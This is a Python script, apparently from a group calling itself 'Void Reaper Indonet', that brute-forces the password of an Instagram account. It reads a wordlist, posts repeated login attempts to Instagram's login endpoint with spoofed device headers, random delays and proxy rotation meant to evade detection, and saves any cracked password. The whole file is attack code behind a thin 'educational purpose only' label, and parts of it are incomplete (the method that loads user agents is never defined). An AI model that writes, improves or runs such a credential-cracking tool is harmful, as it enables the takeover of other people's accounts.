#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# INSTAGRAM MATRIX FORCE v3.0 - VOID REAPER EDITION
# WARNING: FOR EDUCATIONAL PURPOSE ONLY

import requests
import json
import time
import random
import threading
import hashlib
import uuid
from concurrent.futures import ThreadPoolExecutor

class InstagramBreacher:
    def __init__(self):
        self.session = requests.Session()
        self.device_id = f"android-{hashlib.md5(str(uuid.uuid4()).encode()).hexdigest()[:16]}"
        self.user_agents = self._load_user_agents()
        
    def _generate_android_device(self):
        """Generate unique Android device fingerprint"""
        devices = [
            {"model": "SM-G998B", "dpi": "480dpi", "resolution": "1080x2400"},
            {"model": "Pixel 6 Pro", "dpi": "560dpi", "resolution": "1440x3120"},
            {"model": "Xiaomi Mi 11", "dpi": "440dpi", "resolution": "1440x3200"}
        ]
        return random.choice(devices)
    
    def _rotate_proxy(self):
        """Proxy rotation system"""
        # Implementasi proxy rotation
        proxy_list = [
            # SOCKS5/HTTP proxies (diisi manual)
        ]
        return random.choice(proxy_list) if proxy_list else None
    
    def _bypass_webview(self):
        """Bypass Instagram's WebView detection"""
        headers = {
            'X-IG-App-ID': '567067343352427',
            'X-IG-Device-ID': self.device_id,
            'X-IG-Android-ID': f'android-{random.randint(10000000, 99999999)}',
            'User-Agent': random.choice(self.user_agents),
            'Accept-Language': 'en-US,en;q=0.9',
            'X-FB-HTTP-Engine': 'Liger',
            'Connection': 'keep-alive',
        }
        return headers
    
    def login_attempt(self, username, password):
        """Single login attempt with randomized behavior"""
        try:
            # Random delay between attempts
            time.sleep(random.uniform(3, 8))
            
            # Device emulation
            device = self._generate_android_device()
            
            # CSRF token extraction simulation
            csrf_token = hashlib.md5(f"{time.time()}".encode()).hexdigest()[:32]
            
            # Instagram's encrypted password format
            enc_password = f"#PWD_INSTAGRAM_BROWSER:0:{int(time.time())}:{password}"
            
            payload = {
                'username': username,
                'enc_password': enc_password,
                'queryParams': '{}',
                'optIntoOneTap': 'false',
                'trustedDeviceRecords': '{}',
                'device_id': self.device_id,
                'phone_id': str(uuid.uuid4()),
                'adid': str(uuid.uuid4()),
            }
            
            # GraphQL endpoint (real Instagram endpoint)
            endpoint = "https://www.instagram.com/api/v1/web/accounts/login/ajax/"
            
            response = self.session.post(
                endpoint,
                data=payload,
                headers=self._bypass_webview(),
                timeout=30,
                proxies=self._rotate_proxy()
            )
            
            # Result analysis
            if response.status_code == 200:
                data = response.json()
                if data.get('authenticated'):
                    return {'status': 'SUCCESS', 'password': password}
                elif data.get('two_factor_required'):
                    return {'status': '2FA_REQUIRED', 'password': password}
                elif data.get('checkpoint_url'):
                    return {'status': 'CHECKPOINT', 'password': password}
                else:
                    return {'status': 'FAILED', 'password': password}
            else:
                return {'status': 'RATE_LIMITED', 'password': password}
                
        except Exception as e:
            return {'status': 'ERROR', 'error': str(e)}
    
    def distributed_attack(self, username, wordlist_file, max_threads=3):
        """Distributed attack with thread limitation"""
        results = []
        
        # Load wordlist
        with open(wordlist_file, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
        
        print(f"[!] Loaded {len(passwords)} passwords")
        print(f"[!] Starting distributed attack (max {max_threads} threads)")
        
        # Thread pool with rate limiting
        with ThreadPoolExecutor(max_workers=max_threads) as executor:
            futures = []
            for password in passwords[:100]:  # Limiter untuk demo
                future = executor.submit(self.login_attempt, username, password)
                futures.append(future)
            
            for future in futures:
                try:
                    result = future.result(timeout=60)
                    results.append(result)
                    
                    if result['status'] == 'SUCCESS':
                        print(f"\n[+] CRACKED: {result['password']}")
                        executor.shutdown(wait=False)
                        break
                    else:
                        print(f"[-] Attempt: {result['password'][:10]}... | Status: {result['status']}")
                        
                except TimeoutError:
                    print("[!] Request timeout")
        
        return results

# MAIN EXECUTION
if __name__ == "__main__":
    tool = InstagramBreacher()
    
    # CONFIG
    TARGET_USERNAME = "target_username_here"
    WORDLIST_PATH = "passwords.txt"
    
    # RUN
    print("[!] VOID REAPER INDONET - Instagram Matrix Force")
    print("[!] Starting at: " + time.strftime("%Y-%m-%d %H:%M:%S"))
    
    results = tool.distributed_attack(TARGET_USERNAME, WORDLIST_PATH)
    
    # Save results
    with open("crack_results.json", "w") as f:
        json.dump(results, f, indent=4)
    
    print("[!] Operation completed. Results saved.")
